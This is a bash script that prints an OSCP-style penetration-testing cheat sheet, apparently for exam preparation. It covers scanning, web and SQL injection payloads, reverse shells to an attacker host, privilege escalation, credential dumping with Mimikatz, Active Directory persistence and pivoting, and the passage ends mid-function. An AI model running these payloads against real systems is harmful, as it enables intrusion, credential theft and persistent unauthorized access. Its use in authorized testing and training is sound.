#!/usr/bin/env bash
#=============================================================================
#  🐺 The Husky Hacker — Methodology
#  "If you're not enumerating, you're just guessing." — TheHuskyHacker
#  Based on PEN-200 / OSCP Courseware
#  Author: Aaron Gaddis (@TheHuskyHacker)
#  https://github.com/TheHuskyHacker
#=============================================================================
set -euo pipefail

# ── Colors ──────────────────────────────────────────────────────────────────
RED='\033[1;31m'; GRN='\033[1;32m'; YEL='\033[1;33m'; BLU='\033[1;34m'
MAG='\033[1;35m'; CYN='\033[1;36m'; WHT='\033[1;37m'; DIM='\033[2m'
RST='\033[0m'; BLD='\033[1m'; UND='\033[4m'

# ── Helpers ─────────────────────────────────────────────────────────────────
banner() {
  clear
  echo -e "${CYN}"
  cat << 'EOF'

                          __
                       __/  \__
                      /  \__/  \
                     /\__/  \__/\
                    /    \__/    \          _____ _            _   _           _
                   /  /\  __  /\  \        |_   _| |__   ___  | | | |_   _ ___| | ___   _
                  /  /  \/  \/  \  \         | | | '_ \ / _ \ | |_| | | | / __| |/ / | | |
                 /  /    \  /    \  \        | | | | | |  __/ |  _  | |_| \__ \   <| |_| |
                /  /      \/      \  \       |_| |_| |_|\___| |_| |_|\__,_|___/_|\_\\__, |
               /__/   /\    /\   __\  \     | | | | __ _  ___| | _____ _ __         |___/
              /   \  /  \  /  \ /   \  \    | |_| |/ _` |/ __| |/ / _ \ '__|
             /     \/    \/    V     \  \   |  _  | (_| | (__|   <  __/ |
            /_______\____/\____\_____\__\   |_| |_|\__,_|\___|_|\_\___|_|
                   \\    //
                    \\  //      Methodology
                     \\//       github.com/TheHuskyHacker
                      \/

EOF
  echo -e "${RST}"
}

pause() { echo -e "\n${DIM}  [Press ENTER — grab a Monster and keep hunting 🐺⚡]${RST}"; read -r; }

section() {
  echo -e "\n${BLU}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RST}"
  echo -e "  ${BLD}${CYN}$1${RST}"
  echo -e "${BLU}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${RST}\n"
}

cmd() {
  # $1 = description, $2 = command
  printf "  ${GRN}%-45s${RST} ${WHT}%s${RST}\n" "$1" "$2"
}

tip() {
  echo -e "  ${YEL}🐺 $1${RST}"
}

warn() {
  echo -e "  ${RED}⚠  $1${RST}"
}

# ── PHASE 1: ENUMERATION ───────────────────────────────────────────────────
phase_enum() {
  banner
  section "PHASE 1 — ENUMERATION"

  echo -e "  ${MAG}[ 1.1 ] Port Scanning${RST}\n"
  cmd "RustScan all ports → Nmap" "rustscan -a \$IP -- -sC -sV"
  cmd "RustScan quick (top ports)" "rustscan -a \$IP --ulimit 5000"
  cmd "Nmap full TCP scan" "nmap -p- -sV -sC -oN tcp_full.txt \$IP"
  cmd "Nmap UDP top 100" "nmap -sU --top-ports 100 -oN udp_top.txt \$IP"
  cmd "Nmap vuln scripts" "nmap --script=vuln \$IP"

  echo ""
  echo -e "  ${MAG}[ 1.2 ] Service Enumeration${RST}\n"

  echo -e "  ${DIM}── Web (80/443/8080) ──${RST}"
  cmd "Gobuster dir brute" "gobuster dir -u http://\$IP -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,bak"
  cmd "Feroxbuster recursive" "feroxbuster -u http://\$IP -w <wordlist>"
  cmd "Nikto scan" "nikto -h http://\$IP"
  cmd "WhatWeb fingerprint" "whatweb http://\$IP"
  cmd "WPScan (WordPress)" "wpscan --url http://\$IP -e ap,at,u"
  cmd "Curl headers" "curl -i http://\$IP"

  echo ""
  echo -e "  ${DIM}── SMB (139/445) ──${RST}"
  cmd "Enum4linux" "enum4linux -a \$IP"
  cmd "SMBclient list shares" "smbclient -L //\$IP -N"
  cmd "SMBmap permissions" "smbmap -H \$IP"
  cmd "NetExec shares" "nxc smb \$IP --shares"
  cmd "Nmap SMB vulns" "nmap --script=smb-vuln* \$IP"
  cmd "RPC null session" "rpcclient -U '' -N \$IP"

  echo ""
  echo -e "  ${DIM}── DNS (53) ──${RST}"
  cmd "Zone transfer attempt" "host -l \$DOMAIN \$IP"
  cmd "DNSrecon standard" "dnsrecon -d \$DOMAIN -t std"
  cmd "DNSrecon brute" "dnsrecon -d \$DOMAIN -t brt -D /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt"
  cmd "DNSenum" "dnsenum \$DOMAIN"

  echo ""
  echo -e "  ${DIM}── SNMP (161) ──${RST}"
  cmd "SNMP walk" "snmpwalk -v2c -c public \$IP"
  cmd "Community brute" "onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt \$IP"

  echo ""
  echo -e "  ${DIM}── SMTP (25) ──${RST}"
  cmd "User enum (VRFY)" "smtp-user-enum -M VRFY -U users.txt -t \$IP"

  echo ""
  echo -e "  ${DIM}── LDAP (389/636) ──${RST}"
  cmd "LDAP anonymous bind" "ldapsearch -x -H ldap://\$IP -b 'dc=domain,dc=com'"

  echo ""
  echo -e "  ${DIM}── SSH (22) ──${RST}"
  cmd "Banner grab" "nc -nv \$IP 22"
  cmd "SSH login" "ssh user@\$IP"
  cmd "SSH with key" "ssh -i id_rsa user@\$IP"
  cmd "SSH key permissions" "chmod 600 id_rsa"
  cmd "Brute force SSH" "hydra -l <user> -P <wordlist> \$IP ssh"
  cmd "Enum auth methods" "ssh -o PreferredAuthentications=none user@\$IP"
  cmd "SSH legacy algos" "ssh -oKexAlgorithms=+diffie-hellman-group1-sha1 -oHostKeyAlgorithms=+ssh-rsa user@\$IP"
  cmd "Grab SSH host key" "ssh-keyscan \$IP"

  echo ""
  echo -e "  ${DIM}── RDP (3389) ──${RST}"
  cmd "RDP connect" "xfreerdp /u:<user> /p:<pass> /v:\$IP"
  cmd "RDP with hash" "xfreerdp /u:<user> /pth:<ntlm> /v:\$IP"
  cmd "RDP drive mount" "xfreerdp /u:<user> /p:<pass> /v:\$IP /drive:share,/tmp"
  cmd "Nmap RDP check" "nmap --script rdp-ntlm-info -p 3389 \$IP"

  echo ""
  echo -e "  ${DIM}── WinRM (5985/5986) ──${RST}"
  cmd "Evil-WinRM" "evil-winrm -i \$IP -u <user> -p <pass>"
  cmd "Evil-WinRM + hash" "evil-winrm -i \$IP -u <user> -H <ntlm>"
  cmd "NetExec WinRM check" "nxc winrm \$IP -u <user> -p <pass>"

  echo ""
  tip "Always check: searchsploit <service> <version>"
  tip "Save all output: script -a enum_\$IP.log"
  warn "Don't forget UDP — it's how you miss SNMP & TFTP"
  echo ""
  echo -e "  ${CYN}\"Enumerate harder. UNLEASH THE BEAST. 🐺⚡\" — TheHuskyHacker x Monster Energy${RST}"
  pause
}

# ── PHASE 2: EXPLOITATION ─────────────────────────────────────────────────
phase_exploit() {
  banner
  section "PHASE 2 — EXPLOITATION"

  echo -e "  ${MAG}[ 2.1 ] Web Application Attacks${RST}\n"

  echo -e "  ${DIM}── Directory Traversal ──${RST}"
  cmd "LFI /etc/passwd" "curl '\$URL?page=../../../etc/passwd'"
  cmd "Filter bypass" "curl '\$URL?page=....//....//etc/passwd'"

  echo ""
  echo -e "  ${DIM}── LFI → RCE ──${RST}"
  cmd "PHP filter base64" "curl '\$URL?page=php://filter/convert.base64-encode/resource=<file>'"
  cmd "PHP data wrapper RCE" "curl '\$URL?page=data://text/plain,<?php system(\\\$_GET[cmd]); ?>'"
  cmd "Log poisoning" "curl '\$URL?page=/var/log/apache2/access.log&cmd=id'"
  cmd "RFI" "curl '\$URL?page=http://\$LHOST/shell.php'"

  echo ""
  echo -e "  ${DIM}── File Upload ──${RST}"
  cmd "Extension bypass" "Upload .php / .phtml / .phps"
  cmd "MIME type bypass" "Content-Type: image/jpeg"
  cmd "Null byte bypass" "shell.php%00.jpg"

  echo ""
  echo -e "  ${DIM}── Command Injection ──${RST}"
  cmd "Semicolon" "; id"
  cmd "Pipe" "| id"
  cmd "OR" "|| id"
  cmd "Backtick" "\`id\`"
  cmd "Subshell" "\$(id)"

  echo ""
  echo -e "  ${MAG}[ 2.2 ] SQL Injection${RST}\n"
  cmd "Auth bypass" "' OR 1=1-- -"
  cmd "Column count" "' ORDER BY 1-- -"
  cmd "Union inject" "' UNION SELECT 1,2,3-- -"
  cmd "Extract DB info" "' UNION SELECT user(),version(),database()-- -"
  cmd "Enum tables" "' UNION SELECT table_name,null FROM information_schema.tables-- -"
  cmd "MSSQL xp_cmdshell" "'; EXEC xp_cmdshell 'whoami'-- -"
  cmd "Enable xp_cmdshell" "'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE-- -"
  cmd "MSSQL hash steal" "'; EXEC xp_dirtree '\\\\<attacker>\\share'-- -"
  cmd "Write webshell" "' UNION SELECT '<?php system(\$_GET[c]);?>',null INTO OUTFILE '/var/www/html/s.php'-- -"
  cmd "Boolean blind" "' AND 1=1-- -  vs  ' AND 1=2-- -"
  cmd "Time blind" "' AND (SELECT SLEEP(5))-- -"
  warn "sqlmap is NOT allowed on the OSCP exam!"

  echo ""
  echo -e "  ${MAG}[ 2.3 ] Client-Side Attacks${RST}\n"
  cmd "HTA payload" "msfvenom -p windows/shell_reverse_tcp LHOST=\$LHOST LPORT=\$LPORT -f hta-psh -o evil.hta"
  cmd "VBA macro payload" "msfvenom -p windows/shell_reverse_tcp LHOST=\$LHOST LPORT=\$LPORT -f vba"
  cmd "Phishing email" "swaks --to target@corp.com --from hr@corp.com --body 'click' --server \$SMTP"

  echo ""
  echo -e "  ${MAG}[ 2.4 ] Public Exploits${RST}\n"
  cmd "Search ExploitDB" "searchsploit <service> <version>"
  cmd "Mirror exploit" "searchsploit -m <id>"
  cmd "Examine exploit" "searchsploit -x <id>"
  cmd "Cross-compile for Win" "i686-w64-mingw32-gcc exploit.c -o exploit.exe"
  cmd "Compile for Linux" "gcc exploit.c -o exploit"
  tip "Always read exploit code before running — fix IPs, ports, offsets"
  echo ""
  echo -e "  ${CYN}\"Crack another Monster and read the exploit before you run it. 🐺🥤\" — TheHuskyHacker${RST}"

  echo ""
  echo -e "  ${MAG}[ 2.5 ] Reverse Shells & Listeners${RST}\n"
  cmd "Bash reverse shell" "bash -i >& /dev/tcp/\$LHOST/\$LPORT 0>&1"
  cmd "Python reverse shell" "python3 -c 'import socket,os,pty;...'"
  cmd "PS encoded revshell" "powershell -e <base64>"
  cmd "MSFvenom Linux ELF" "msfvenom -p linux/x64/shell_reverse_tcp LHOST=\$LHOST LPORT=\$LPORT -f elf -o shell.elf"
  cmd "MSFvenom Win EXE" "msfvenom -p windows/x64/shell_reverse_tcp LHOST=\$LHOST LPORT=\$LPORT -f exe -o shell.exe"
  cmd "Netcat listener" "nc -nvlp \$LPORT"

  echo ""
  echo -e "  ${DIM}── Shell Stabilization ──${RST}"
  cmd "Upgrade to PTY" "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'"
  cmd "Full interactive" "Ctrl+Z → stty raw -echo; fg"
  cmd "Set terminal" "export TERM=xterm"
  cmd "Fix size" "stty rows <r> cols <c>"
  pause
}

# ── PHASE 3: PRIVILEGE ESCALATION ──────────────────────────────────────────
phase_privesc() {
  banner
  section "PHASE 3 — PRIVILEGE ESCALATION"

  echo -e "  ${MAG}[ 3.1 ] Windows PrivEsc${RST}\n"

  echo -e "  ${DIM}── Enumeration ──${RST}"
  cmd "Whoami all" "whoami /all"
  cmd "Local admins" "net localgroup administrators"
  cmd "Systeminfo" "systeminfo"
  cmd "Service binaries" "wmic service get name,pathname,startmode"
  cmd "File permissions" "icacls \"<path>\""
  cmd "AlwaysInstallElevated" "reg query HKLM\\...\\Installer /v AlwaysInstallElevated"
  cmd "Saved creds" "cmdkey /list"
  cmd "PS history" "type ...\\PSReadLine\\ConsoleHost_history.txt"
  cmd "WinPEAS" "winPEASx64.exe"
  cmd "SharpUp" ".\\SharpUp.exe audit"
  cmd "PowerUp" "PowerUp.ps1; Invoke-AllChecks"

  echo ""
  echo -e "  ${DIM}── Exploitation ──${RST}"
  cmd "Modify service binary" "sc config <svc> binpath= \"C:\\shell.exe\""
  cmd "Restart service" "sc start <svc>"
  cmd "PrintSpoofer" "PrintSpoofer.exe -i -c cmd"
  cmd "GodPotato" "GodPotato.exe -cmd \"cmd /c <command>\""
  cmd "JuicyPotato" "JuicyPotato.exe -l 1337 -p cmd.exe -a \"/c <cmd>\" -t *"
  cmd "Saved creds run" "runas /savecred /user:admin cmd.exe"
  cmd "MSI exploit" "msiexec /quiet /qn /i evil.msi"
  cmd "Unquoted service" "wmic service get name,pathname | findstr /v /i \"C:\\Windows\""
  cmd "Registry autoruns" "reg query HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"
  cmd "Scheduled tasks" "schtasks /query /fo LIST /v"
  cmd "DLL hijacking" "Procmon → find missing DLLs → replace with payload"
  cmd "Token impersonation" "incognito.exe list_tokens -u"
  cmd "SeBackupPrivilege" "robocopy /B C:\\Windows\\NTDS . ntds.dit"
  tip "SeImpersonate → Potato family (PrintSpoofer, GodPotato, JuicyPotato)"
  tip "Check service permissions: accesschk.exe /accepteula -uwcqv <user> <svc>"

  echo ""
  echo -e "  ${MAG}[ 3.2 ] Linux PrivEsc${RST}\n"

  echo -e "  ${DIM}── Enumeration ──${RST}"
  cmd "Current user/groups" "id"
  cmd "Kernel info" "uname -a"
  cmd "Distro info" "cat /etc/os-release"
  cmd "Sudo permissions" "sudo -l"
  cmd "SUID binaries" "find / -perm -4000 -type f 2>/dev/null"
  cmd "Capabilities" "getcap -r / 2>/dev/null"
  cmd "Cron jobs" "cat /etc/crontab && ls -la /etc/cron*"
  cmd "Listening ports" "ss -tulnp"
  cmd "Writable files" "find / -writable -type f 2>/dev/null"
  cmd "Config files" "find / -name '*.conf' -type f 2>/dev/null"
  cmd "LinPEAS" "linpeas.sh"
  cmd "LSE" "./lse.sh -l1"

  echo ""
  echo -e "  ${DIM}── Exploitation ──${RST}"
  cmd "Sudo abuse" "sudo <binary>  (check GTFOBins)"
  cmd "Run as user" "sudo -u <user> <command>"
  cmd "Writable cron" "Replace cron script with reverse shell"
  cmd "Writable /etc/passwd" "echo 'root2:$(openssl passwd pass123):0:0::/root:/bin/bash' >> /etc/passwd"
  cmd "Kernel exploits" "DirtyPipe, PwnKit — match uname -r"
  cmd "NFS no_root_squash" "showmount -e \$IP → mount, create SUID shell"
  cmd "Docker escape" "docker run -v /:/mnt --rm -it alpine chroot /mnt sh"
  tip "GTFOBins.github.io — SUID/sudo/capabilities reference"
  tip "husky-privesc covers both Windows & Linux enumeration"

  echo ""
  echo -e "  ${DIM}── SSH Post-Exploit ──${RST}"
  cmd "Grab SSH keys" "find / -name id_rsa -o -name id_ed25519 2>/dev/null"
  cmd "Grab authorized_keys" "cat ~/.ssh/authorized_keys"
  cmd "SSH agent hijack" "SSH_AUTH_SOCK=/tmp/ssh-*/agent.* ssh-add -l"
  cmd "Add your key" "echo '<your_pub_key>' >> ~/.ssh/authorized_keys"
  cmd "SSH as another user" "ssh -i /home/<user>/.ssh/id_rsa <user>@localhost"
  cmd "SSH port forward" "ssh -L <local>:127.0.0.1:<remote> user@\$IP"
  cmd "SSH dynamic SOCKS" "ssh -D 1080 user@\$IP"
  cmd "SSH reverse tunnel" "ssh -R <remote>:127.0.0.1:<local> user@<attacker>"
  cmd "sshpass login" "sshpass -p '<password>' ssh user@\$IP"
  cmd "SSH escape shell" "~C (then -L or -D for live tunnel)"
  tip "Always check /home/*/.ssh/ and /root/.ssh/ for keys"
  echo ""
  echo -e "  ${CYN}\"SeImpersonate? That's just Monster giving you wings. Potato it up. 🥔⚡\" — TheHuskyHacker${RST}"
  pause
}

# ── PHASE 4: PIVOTING ─────────────────────────────────────────────────────
phase_pivot() {
  banner
  section "PHASE 4 — PIVOTING & TUNNELING"

  echo -e "  ${MAG}[ 4.1 ] Identify Internal Networks${RST}\n"
  cmd "Linux routes" "ip route"
  cmd "Linux interfaces" "ip addr"
  cmd "Windows routes" "route print"
  cmd "Windows interfaces" "ipconfig /all"
  tip "Look for dual-homed hosts (multiple NICs)"

  echo ""
  echo -e "  ${MAG}[ 4.2 ] Ligolo-ng (Preferred)${RST}\n"
  cmd "Start proxy (attacker)" "./proxy -selfcert -laddr 0.0.0.0:11601"
  cmd "Agent on pivot" "./agent -connect \$LHOST:11601 -ignore-cert"
  cmd "Select session" "session"
  cmd "View interfaces" "ifconfig"
  cmd "Start tunnel" "start"
  cmd "Add route (attacker)" "sudo ip route add <internal_net>/24 dev ligolo"
  cmd "Add listener (revshell)" "listener_add --addr 0.0.0.0:<port> --to 127.0.0.1:<port> --tcp"
  tip "Ligolo is exam-friendly — no SOCKS config needed!"
  echo -e "  ${CYN}\"Another subnet? Reload the Monster. The husky smells more targets. 🐺🔥\" — TheHuskyHacker${RST}"

  echo ""
  echo -e "  ${MAG}[ 4.3 ] SSH Tunneling${RST}\n"
  cmd "Local port forward" "ssh -L <lport>:<target>:<rport> user@\$PIVOT"
  cmd "Remote port forward" "ssh -R <rport>:127.0.0.1:<lport> user@\$LHOST"
  cmd "Dynamic SOCKS proxy" "ssh -D 1080 user@\$PIVOT"
  cmd "Background tunnel" "ssh -N -f -L <lport>:<target>:<rport> user@\$PIVOT"
  cmd "Use SOCKS proxy" "proxychains <command>"
  tip "Edit /etc/proxychains4.conf → socks5 127.0.0.1 1080"

  echo ""
  echo -e "  ${MAG}[ 4.4 ] Chisel${RST}\n"
  cmd "Server (attacker)" "chisel server -p <port> --reverse"
  cmd "Reverse SOCKS" "./chisel client \$LHOST:<port> R:socks"
  cmd "Reverse port forward" "./chisel client \$LHOST:<port> R:<lport>:<target>:<rport>"

  echo ""
  echo -e "  ${MAG}[ 4.5 ] Other Methods${RST}\n"
  cmd "Socat forward" "socat TCP-LISTEN:<lport>,fork TCP:<target>:<rport>"
  cmd "Windows netsh" "netsh interface portproxy add v4tov4 listenport=<lp> connectport=<rp> connectaddress=<target>"
  cmd "Plink (Windows SSH)" "plink.exe -ssh -l user -pw pass -R <rp>:127.0.0.1:<lp> \$LHOST"

  echo ""
  echo -e "  ${MAG}[ 4.6 ] DPI Bypass${RST}\n"
  cmd "DNS tunnel server" "dnscat2-server <domain>"
  cmd "DNS tunnel client" "./dnscat <domain>"
  cmd "Iodine DNS tunnel" "iodine -f -P <password> <domain> <ip>"
  pause
}

# ── PHASE 5: ACTIVE DIRECTORY ─────────────────────────────────────────────
phase_ad() {
  banner
  section "PHASE 5 — ACTIVE DIRECTORY"

  echo -e "  ${MAG}[ 5.1 ] AD Enumeration${RST}\n"

  echo -e "  ${DIM}── Manual ──${RST}"
  cmd "Domain users" "net user /domain"
  cmd "Domain admins" "net group \"Domain Admins\" /domain"
  cmd "Domain controllers" "nltest /dclist:<domain>"
  cmd "User SPNs" "setspn -L <user>"
  cmd "PS: All users" "Get-ADUser -Filter * -Properties *"
  cmd "PS: All groups" "Get-ADGroup -Filter *"

  echo ""
  echo -e "  ${DIM}── BloodHound ──${RST}"
  cmd "Remote collection" "bloodhound-python -u <user> -p <pass> -d <domain> -ns <dc> -c All"
  cmd "Windows collection" ".\\SharpHound.exe -c All"
  tip "Look for: shortest path to DA, Kerberoastable, AS-REP roastable"

  echo ""
  echo -e "  ${DIM}── PowerView ──${RST}"
  cmd "Load module" "Import-Module .\\PowerView.ps1"
  cmd "Enum users" "Get-DomainUser"
  cmd "Enum groups" "Get-DomainGroup"
  cmd "Find shares" "Find-DomainShare"
  cmd "Find local admin" "Find-LocalAdminAccess"
  cmd "Check ACLs" "Get-ObjectAcl -Identity <user>"
  cmd "Exploitable ACLs" "Invoke-ACLScanner -ResolveGUIDs"
  cmd "Enum GPOs" "Get-DomainGPO"

  echo ""
  echo -e "  ${MAG}[ 5.2 ] AD Authentication Attacks${RST}\n"
  cmd "AS-REP roast (Linux)" "impacket-GetNPUsers <domain>/ -usersfile users.txt -no-pass"
  cmd "AS-REP roast (Win)" ".\\Rubeus.exe asreproast /nowrap"
  cmd "Kerberoast (Linux)" "impacket-GetUserSPNs <domain>/<user>:<pass> -request"
  cmd "Kerberoast (Win)" ".\\Rubeus.exe kerberoast /nowrap"
  cmd "Crack AS-REP" "hashcat -m 18200 asrep.txt <wordlist>"
  cmd "Crack TGS" "hashcat -m 13100 tgs.txt <wordlist>"
  cmd "DCSync all" "impacket-secretsdump <domain>/<user>:<pass>@<dc>"
  cmd "DCSync krbtgt" "mimikatz \"lsadump::dcsync /domain:<dom> /user:krbtgt\""
  cmd "Export tickets" "mimikatz \"sekurlsa::tickets /export\""
  cmd "Harvest TGTs" ".\\Rubeus.exe harvest /interval:30"

  echo ""
  echo -e "  ${MAG}[ 5.3 ] Lateral Movement${RST}\n"
  cmd "PsExec" "impacket-psexec <domain>/<user>:<pass>@<target>"
  cmd "WMIExec" "impacket-wmiexec <domain>/<user>:<pass>@<target>"
  cmd "SMBExec" "impacket-smbexec <domain>/<user>:<pass>@<target>"
  cmd "AtExec" "impacket-atexec <domain>/<user>:<pass>@<target> <cmd>"
  cmd "Evil-WinRM" "evil-winrm -i <target> -u <user> -p <pass>"
  cmd "RDP" "xfreerdp /u:<user> /p:<pass> /v:<target>"
  cmd "NetExec exec" "nxc smb <range> -u <user> -p <pass> -x 'whoami'"
  cmd "PS remoting" "Enter-PSSession -ComputerName <target>"

  echo ""
  echo -e "  ${DIM}── Pass-the-Hash ──${RST}"
  cmd "PtH PsExec" "impacket-psexec <domain>/<user>@<target> -hashes :<ntlm>"
  cmd "PtH Evil-WinRM" "evil-winrm -i <target> -u <user> -H <ntlm>"
  cmd "PtH NetExec" "nxc smb <target> -u <user> -H <ntlm>"
  cmd "Responder capture" "responder -I <interface>"
  cmd "NTLM relay" "impacket-ntlmrelayx -t <target> -smb2support"

  echo ""
  echo -e "  ${MAG}[ 5.4 ] AD Persistence${RST}\n"
  cmd "Golden ticket" "mimikatz \"kerberos::golden /user:Administrator /domain:<dom> /sid:<sid> /krbtgt:<hash> /ptt\""
  cmd "Silver ticket" "mimikatz \"kerberos::golden ... /target:<srv> /service:<svc> /rc4:<hash> /ptt\""
  cmd "Skeleton key" "mimikatz \"misc::skeleton\"  (password: mimikatz)"
  cmd "Add domain user" "net user <user> <pass> /add /domain"
  cmd "Add to DA" "net group \"Domain Admins\" <user> /add /domain"

  echo ""
  echo -e "  ${MAG}[ 5.5 ] ACL Abuse${RST}\n"
  cmd "GenericAll → reset pw" "Set-DomainUserPassword -Identity <target> -AccountPassword (ConvertTo-SecureString '<pass>' -AsPlainText -Force)"
  cmd "GenericWrite → SPN" "Set-DomainObject -Identity <target> -SET @{serviceprincipalname='fake/spn'}"
  cmd "WriteDACL → add to grp" "Add-DomainGroupMember -Identity 'Domain Admins' -Members <user>"

  echo ""
  echo -e "  ${MAG}[ 5.6 ] ADCS Attacks${RST}\n"
  cmd "Certipy find vulns" "certipy find -u <user>@<domain> -p <pass> -dc-ip <dc> -vulnerable"
  cmd "Certipy ESC1" "certipy req -u <user>@<domain> -p <pass> -ca <CA> -template <vuln-tmpl> -upn administrator@<domain>"
  cmd "Certipy auth w/ cert" "certipy auth -pfx admin.pfx -dc-ip <dc>"
  cmd "Certify find (Win)" ".\\Certify.exe find /vulnerable"
  cmd "Certify request (Win)" ".\\Certify.exe request /ca:<CA> /template:<tmpl> /altname:administrator"
  tip "ADCS ESC1-ESC8 — if certs are misconfigured, it's often game over"

  echo ""
  echo -e "  ${MAG}[ 5.7 ] Token & Delegation${RST}\n"
  cmd "Unconstrained deleg" "Get-DomainComputer -Unconstrained"
  cmd "Constrained deleg" "Get-DomainComputer -TrustedToAuth"
  cmd "RBCD attack" "impacket-rbcd <domain>/<user>:<pass> -delegate-to <target>\\$ -delegate-from <controlled>\\$ -dc-ip <dc> -action write"
  cmd "S4U2Self/Proxy" "impacket-getST -spn <service>/<target> -impersonate Administrator <domain>/<user>:<pass>"
  cmd "Token impersonation" "incognito.exe list_tokens -u && incognito.exe execute -c \"<domain>\\<user>\" cmd.exe"

  echo ""
  echo -e "  ${MAG}[ 5.8 ] Credential Harvesting${RST}\n"
  cmd "LAPS password" "Get-ADComputer -Filter * -Properties ms-Mcs-AdmPwd | Select-Object Name, ms-Mcs-AdmPwd"
  cmd "LAPS via nxc" "nxc ldap <dc> -u <user> -p <pass> -M laps"
  cmd "gMSA password" "nxc ldap <dc> -u <user> -p <pass> --gmsa"
  cmd "DPAPI creds" "mimikatz \"dpapi::cred /in:C:\\...\\Credentials\\<guid>\""
  cmd "SAM dump" "reg save HKLM\\SAM sam.bak && reg save HKLM\\SYSTEM system.bak"
  cmd "Extract SAM" "impacket-secretsdump -sam sam.bak -system system.bak LOCAL"
  cmd "LSA secrets" "mimikatz \"lsadump::secrets\""
  cmd "WiFi passwords" "netsh wlan show profiles && netsh wlan show profile <name> key=clear"
  pause
}

# ── PHASE 6: PASSWORD ATTACKS ──────────────────────────────────────────────
phase_passwords() {
  banner
  section "PHASE 6 — PASSWORD ATTACKS"

  echo -e "  ${MAG}[ 6.1 ] Network Brute Force${RST}\n"
  cmd "Hydra SSH" "hydra -l <user> -P <wordlist> \$IP ssh"
  cmd "Hydra FTP" "hydra -l <user> -P <wordlist> \$IP ftp"
  cmd "Hydra RDP" "hydra -l <user> -P <wordlist> \$IP rdp"
  cmd "Hydra HTTP POST" "hydra -l <user> -P <wl> \$IP http-post-form '/login:user=^USER^&pass=^PASS^:F=invalid'"
  cmd "NetExec SMB spray" "nxc smb \$IP -u <user> -p <wordlist>"
  cmd "NetExec WinRM spray" "nxc winrm \$IP -u users.txt -p passwords.txt"
  cmd "Evil-WinRM shell" "evil-winrm -i \$IP -u <user> -p <pass>"
  cmd "Kerbrute user enum" "kerbrute userenum -d <domain> --dc <dc> users.txt"
  cmd "Kerbrute spray" "kerbrute passwordspray -d <domain> --dc <dc> users.txt <password>"

  echo ""
  echo -e "  ${MAG}[ 6.2 ] Hash Cracking${RST}\n"
  cmd "Hashcat dictionary" "hashcat -m <mode> hash.txt <wordlist>"
  cmd "Hashcat + rules" "hashcat -m <mode> hash.txt <wordlist> -r rules/best64.rule"
  cmd "John dictionary" "john hash.txt --wordlist=<wordlist>"
  cmd "John + rules" "john hash.txt --rules --wordlist=<wordlist>"
  cmd "John show results" "john --show hash.txt"

  echo ""
  echo -e "  ${DIM}── Common Hash Modes ──${RST}"
  cmd "MD5" "-m 0"
  cmd "SHA1" "-m 100"
  cmd "NTLM" "-m 1000"
  cmd "sha512crypt (Linux)" "-m 1800"
  cmd "bcrypt" "-m 3200"
  cmd "NetNTLMv2" "-m 5600"
  cmd "Kerberoast TGS" "-m 13100"
  cmd "AS-REP roast" "-m 18200"

  echo ""
  echo -e "  ${MAG}[ 6.3 ] Hash Extraction${RST}\n"
  cmd "Remote SAM/NTDS dump" "impacket-secretsdump <domain>/<user>:<pass>@\$IP"
  cmd "Mimikatz logonpasswords" "mimikatz \"sekurlsa::logonpasswords\""
  cmd "Mimikatz SAM dump" "mimikatz \"lsadump::sam\""
  cmd "DCSync specific user" "mimikatz \"lsadump::dcsync /user:administrator\""
  cmd "Responder capture" "responder -I <interface>"
  cmd "NTLM relay" "impacket-ntlmrelayx -t <target> -smb2support"
  pause
}

# ── PHASE 7: FILE TRANSFERS ───────────────────────────────────────────────
phase_transfers() {
  banner
  section "PHASE 7 — FILE TRANSFERS"

  echo -e "  ${MAG}[ 7.1 ] Hosting Files (Attacker)${RST}\n"
  cmd "Python HTTP server" "python3 -m http.server 80"
  cmd "SMB share (impacket)" "impacket-smbserver share . -smb2support"

  echo ""
  echo -e "  ${MAG}[ 7.2 ] Downloading (Linux Target)${RST}\n"
  cmd "wget" "wget http://\$LHOST/file.sh"
  cmd "curl" "curl http://\$LHOST/file.sh -o file.sh"
  cmd "SCP" "scp file.txt user@<target>:/tmp/"

  echo ""
  echo -e "  ${MAG}[ 7.3 ] Downloading (Windows Target)${RST}\n"
  cmd "certutil" "certutil -urlcache -split -f http://\$LHOST/file.exe file.exe"
  cmd "PowerShell IWR" "iwr -uri http://\$LHOST/file.exe -outfile file.exe"
  cmd "SMB copy" "copy \\\\\$LHOST\\share\\file.exe ."
  pause
}

# ── QUICK REFERENCE ────────────────────────────────────────────────────────
quick_ref() {
  banner
  section "🎯 QUICK REFERENCE — Exam Day Checklist"

  echo -e "  ${CYN}\"24 hours. Unlimited Monsters. The husky doesn't sleep until it's done. 🐺⚡\" — TheHuskyHacker${RST}"
  echo ""
  echo -e "  ${YEL}1.${RST}  Scan ALL ports on EVERY target  ${DIM}(rustscan -a \$IP -- -sC -sV)${RST}"
  echo -e "  ${YEL}2.${RST}  Don't forget UDP                ${DIM}(nmap -sU --top-ports 100 \$IP)${RST}"
  echo -e "  ${YEL}3.${RST}  Enumerate EVERY service — read banners, check versions"
  echo -e "  ${YEL}4.${RST}  searchsploit <service> <version> for EVERY version found"
  echo -e "  ${YEL}5.${RST}  Web: gobuster + nikto + manual browsing + source code"
  echo -e "  ${YEL}6.${RST}  Try default creds ${DIM}(admin:admin, admin:password, sa:sa)${RST}"
  echo -e "  ${YEL}7.${RST}  Got a shell? Stabilize IMMEDIATELY ${DIM}(pty + stty)${RST}"
  echo -e "  ${YEL}8.${RST}  PrivEsc: linpeas/winpeas FIRST, then manual checks"
  echo -e "  ${YEL}9.${RST}  Check internal networks — ${DIM}ip route / ipconfig${RST}"
  echo -e "  ${YEL}10.${RST} Pivot with Ligolo → scan internal network"
  echo -e "  ${YEL}11.${RST} AD: BloodHound → Kerberoast → lateral movement → DC"
  echo -e "  ${YEL}12.${RST} Screenshot ${BLD}proof.txt + whoami + ipconfig/ifconfig${RST}"
  echo ""
  echo -e "  ${RED}━━━ EXAM RESTRICTIONS ━━━${RST}"
  warn "sqlmap is NOT allowed on the OSCP exam"
